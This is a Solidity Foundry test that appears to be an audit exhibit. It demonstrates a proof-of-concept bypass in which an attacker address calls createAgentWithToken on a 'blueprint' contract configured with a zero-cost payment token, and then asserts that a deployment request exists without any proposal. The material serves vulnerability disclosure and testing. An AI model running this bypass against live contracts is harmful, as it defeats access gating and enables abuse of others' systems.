// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // Admin configures a zero-cost payment token (normal configuration)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 freshProjectId = keccak256("fresh-project-l02");
        string memory base64Proposal = "dummy-proposal";
        string memory serverURL = "http://example.com";
        address privateWorker = attacker;
        address tokenAddress = address(mockToken);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            freshProjectId,
            base64Proposal,
            privateWorker,
            serverURL,
            tokenAddress
        );

        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed: deployment without proposal should succeed");

        // Deployment request was created without any proposal
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "deployment request should exist");
    }
}
